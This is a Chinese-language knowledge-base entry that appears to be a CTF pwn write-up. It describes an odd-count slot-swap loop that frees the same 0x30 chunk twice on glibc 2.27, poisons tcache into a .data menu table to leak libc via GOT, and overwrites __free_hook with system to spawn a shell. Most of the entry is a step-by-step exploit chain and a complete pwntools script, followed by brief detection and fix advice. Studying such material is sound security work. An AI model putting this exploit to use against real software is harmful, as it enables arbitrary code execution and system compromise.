---
id: binary-pwn-heap-odd-slot-swap-double-free-tcache-poison-menu-got-leak-freehook-system
title: 奇数槽位交换循环 i == n-1-i 双重 free（glibc 2.27 tcache 无检测）→ 毒化 tcache 到 .data 菜单指针表 → 借菜单 puts 打印 GOT 泄 libc → __free_hook=system 后 free("/bin/sh")
type: scenario
domain: binary
path: binary/pwn/heap
technique: odd-slot-swap-loop-double-free-tcache-poison-menu-got-leak-freehook
tags:
- pwn
- heap
- tcache
- double-free
- glibc
- glibc-2.27
- freehook
- got-leak
cve: []
severity: high
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/binary/pwn/heap/binary-pwn-heap-odd-slot-swap-double-free-tcache-poison-menu-got-leak-freehook-system/
draft: false
kb_aliases:
- 奇数槽位 double free
- 槽位对调 双重释放
- swap 循环 tcache dup
- glibc 2.27 tcache 双重释放
- 菜单表 tcache 毒化
- 菜单 puts 泄露 GOT
- __free_hook system
---

## 一句话结论

堆槽位管理程序在「交换槽位」函数里写 `for (i = 0; i <= n/2; ++i)`：槽位总数 n 为奇数时中间那轮 `i == n-1-i` 指向同一个槽位，而两个指针的置空写在两次 free 之后，于是同一个 `0x30` 堆块被连续 free 两次（glibc 2.27 tcache 无 double-free 检测），形成程序逻辑自带的 tcache dup。利用它把 tcache `0x40` bin 的 head 投毒到 `.data` 上的菜单指针表（`0x404020`），借菜单 `puts(g_menu[i])` 把 GOT 里的 puts/free/fgets 当字符串打印泄 libc；再把 tcache 一路投到 `__free_hook` 写 `system`，最后 `free("/bin/sh")` 拿 shell。

## 原理

- **程序**：`g_slot_count` 限制在 3..16；菜单 1 `imprint_slot`：`g_slots[slot] = malloc(0x30)` + `fgets(..., 48)`（不检查槽位是否已占用，可泄漏旧块）；菜单 2 `open_at_the_close`：先 `strncmp(spell, "I open at the close", 0x13)` 校验口令，通过后对 `i = 0..n/2` 把 `g_slots[i]` 与 `g_slots[n-1-i]` 对调——各自 `strcpy` 到栈上缓冲 → `free` 原块 → 两个槽位指针置 nullptr → `malloc(0x30)` + `strcpy` 写回。
- **双重释放点**：n 为奇数时最后一轮 `i == n-1-i`，同一指针先 `strcpy(swap_lo, g_slots[i])` + `free(g_slots[i])`，此时 `g_slots[n-1-i]` 还没被置空，于是再次 `strcpy(swap_hi, ...)` + `free(...)` —— 同一 `0x30` 块被 free 两次（glibc 2.27 tcache 不查 double-free）。
- **tcache dup 的效果**：两次 free 后 `0x40` bin 自环（head = chunk、chunk->next = chunk、counts=2）。随后两次 `malloc(0x30)` 都返回同一块：第一次 `strcpy(g_slots[n-1-i], swap_lo)` 把旧内容（攻击者 `imprint` 写入的 8 字节）写进块头；第二次 malloc 时 tcache 从块头读 `next` = 那 8 字节，再 `strcpy(g_slots[i], swap_hi)` 写回后，**tcache head 就是攻击者指定的地址**，下一次 `malloc(0x30)` 直接返回它。
- **投毒到菜单表泄 libc**：把中间槽位内容写成 `p64(0x404020)`（`g_menu` 菜单指针数组，4 条 `char *`），下一次 `imprint` 的 malloc 返回 `0x404020`，`fgets` 直接改写 `g_menu[0..3]` 为 `[0x404040, puts@got, free@got, fgets@got]`；菜单打印循环 `for slot in 0..3: puts(g_menu[slot])` 于是执行 `puts(puts@got)` 等，把 GOT 项内容（libc 地址，读到 NUL 前 6 字节）打印出来；同时在 `0x404040` 处写 `0x404020` 让菜单表能继续打印并保持链头。
- **写 `__free_hook = system`**：继续用同一投毒链把 tcache head 导向 `0x404040` 再导向 `__free_hook`：`imprint(1, p64(__free_hook))` 让 `*(0x404040) = __free_hook`；`imprint(1, p64(0x404040)*3)` 拿回 `0x404020` 写回可读指针（防菜单打印崩溃）；`imprint(1, b"junk")` 拿 `0x404040` 后 head 变为 `__free_hook`；`imprint(1, p64(system))` 让 malloc 返回 `__free_hook` 并由 `fgets` 写入 `system`。
- **触发**：`imprint(1, b"/bin/sh\x00")` 时 tcache 已空，从堆上新分一块写 `/bin/sh`；再次走交换函数，i=0 的 `free(g_slots[0])`（指向 `.data` 菜单区的伪指针）先触发一次 `system("@@@")`（原文 exp 输出 `sh: 1: @@@: not found`），i=1 的 `free(g_slots[1])` 触发 `system("/bin/sh")` → shell。

## 触发条件

- 槽位数 n 为奇数（3..16 中的 3/5/7…），且中间槽位 `g_slots[n-1-i]` 非空（被 `malloc(0x30)` 占住）才会走到同一指针的两次 free。
- 能通过口令校验进入交换函数（原文 exp 直接发送口令 `I open at the close`）。
- glibc 2.27 的 tcache（无 double-free 检测）；堆块大小与 tcache `0x40` bin 匹配（`malloc(0x30)`）。
- 程序有可打印指针的可控 `.data` 数组与 GOT；非 PIE（或先泄地址）；后续 `malloc(0x30)` 的返回受 tcache head 控制。

## 利用步骤

1. **设奇数槽位数**：`set_cap(3)`。
2. **埋目标地址**：`imprint(1, p64(0x404020))`——中间槽位内容（也是 swap_lo 的源）为 `.data` 菜单表地址。
3. **触发双 free**：`open_at_close()` 并发送口令；n=3 时 i=0 处理空槽 0/2，i=1 对同一块 free 两次 → 两次 malloc/strcpy 后 tcache head = `0x404020`。
4. **改写菜单表泄 libc**：`pay = p64(0x404040) + p64(puts@got) + p64(free@got) + p64(fgets@got) + p64(0x404020)`；`imprint(0, pay)` 让 malloc 返回 `0x404020` 写入；读菜单打印的 6 字节得 puts 地址，`libc.address = leak - libc.sym["puts"]`。
5. **把 tcache 投到 `__free_hook`**：`imprint(1, p64(libc.sym["__free_hook"]))` → `imprint(1, p64(0x404040)*3)` → `imprint(1, b"junk")` → `imprint(1, p64(libc.sym["system"]))`。
6. **触发 system**：`imprint(1, b"/bin/sh\x00")`，再调 `open_at_close()` → `free(g_slots[1])` → `system("/bin/sh")`，交互拿 shell。

## PoC

```python
from pwn import *
context(os='linux', arch='amd64')
elf = ELF('./chall')
libc = ELF('./libc.so.6')

def set_cap(n):
    io.sendlineafter(b"Set maximum", str(n).encode())

def cmd(choice):
    io.sendlineafter(b"\n: ", str(choice).encode())

def imprint(index, data):
    cmd(1)
    io.sendlineafter(b"Memory Slot: ", str(index).encode())
    io.sendlineafter(b"Touch Imprint Data: ", data)

def open_at_close():
    cmd(2)
    io.sendlineafter(b"Whisper the secret spell: ", b"I open at the close")

set_cap(3)                       # 奇数容量
imprint(1, p64(0x404020))        # 中间槽位埋"下一次要分配的地址"（菜单表）
open_at_close()                  # i=1 同一块 free 两次 → tcache dup；head 被写成 0x404020

pay  = p64(0x404040)             # g_menu[0] -> 跳板
pay += p64(0x403fa8)             # g_menu[1] -> puts@got
pay += p64(0x403f90)             # g_menu[2] -> free@got
pay += p64(0x403fd0)             # g_menu[3] -> fgets@got
pay += p64(0x404020)             # 0x404040 处指回 0x404020
imprint(0, pay)                  # malloc 返回 0x404020，直接改写菜单表
leak = u64(io.recvn(6).ljust(8, b'\x00'))   # 菜单 puts 打印 puts@got
libc.address = leak - libc.sym["puts"]

imprint(1, p64(libc.sym["__free_hook"]))  # 拿 0x404040，*(0x404040) = __free_hook
imprint(1, p64(0x404040) * 3)             # 拿 0x404020，写回 3 个可读指针
imprint(1, b"junk")                       # 拿 0x404040，此时 head 变成 __free_hook
imprint(1, p64(libc.sym["system"]))       # 拿 __free_hook → 写 system
imprint(1, b"/bin/sh\x00")                # tcache 已空 → 新堆块写 /bin/sh
open_at_close()                           # i=1 那轮 free(g_slots[1]) → system("/bin/sh")
io.interactive()
```

```text
# 原文调试输出（节选）
tcachebins 0x40 [0]: 0x404020 --> 0x404040 ...
...
sh: 1: @@@: not found      # i=0 free(g_slots[0]=.data 伪指针) → system("@@@") 的残留输出
$ ls                       # i=1 free("/bin/sh") → shell
```

## 变体与关联

- **变体**：能触发同一块两次 free 的「成对处理」循环常见于 `for i in 0..n/2` 处理 `arr[i]`/`arr[n-1-i]`：奇数 n 时中间轮 `i == n-1-i` 命中同一元素；修复是在第一次操作后立刻置空指针，或把循环条件写成 `i < n-1-i`。本链用 tcache dup 把「下一次 malloc 的返回地址」变成任意地址（.data 菜单表/指针坟场/`__free_hook`）。
- **关联**：[[binary-pwn-heap-tcache-dup-double-free-freehook-system]]（tcache dup 通用原理：free 两次形成自环、两次 malloc 拿同一块再改 fd）、[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]（菜单堆题 UAF + tcache 投毒 `__free_hook=system`）、[[binary-pwn-heap-glibc227-realloc-menu-tcache-fill-unsorted-stdout-partial-overwrite-freehook-onegadget]]（glibc 2.27 菜单题 free_hook 链）、[[ctf-pwn-glibc227-tcache-fill-same-chunk-unsorted-show-leak-freehook]]（glibc 2.27 重复 free 填满 tcache 的另一条链）。
- **边界**：依赖 glibc 2.27（tcache 无 double-free 检测）；n 必须奇数且中间槽位非空；exp 依赖非 PIE 的 `.data`（菜单表 `0x404020`）与 GOT 固定地址，PIE 下需先泄地址；第三次 `open_at_close` 时 i=0 会先对伪造指针触发一次 `system`（打印 `@@@` 类报错）属预期行为。

## 检测与防御

- **防御**：成对交换循环写成 `i < n-1-i`（或 `i < n/2`），并在第一次处理后就置空/交换槽位指针；避免「拷贝 → free → 再拷贝 → 再 free」的写法能保证同一指针不会被两次 free；升级到带 tcache double-free 检测（key 字段）的 glibc。
- **检测**：运行期对 malloc/free 监控同一 chunk 连续 free、tcache 自环、malloc 返回 `.bss/.data` 地址等异常；菜单打印把指针数组当字符串输出前应校验指针范围（防止被改写为 GOT/任意地址泄漏 libc）。
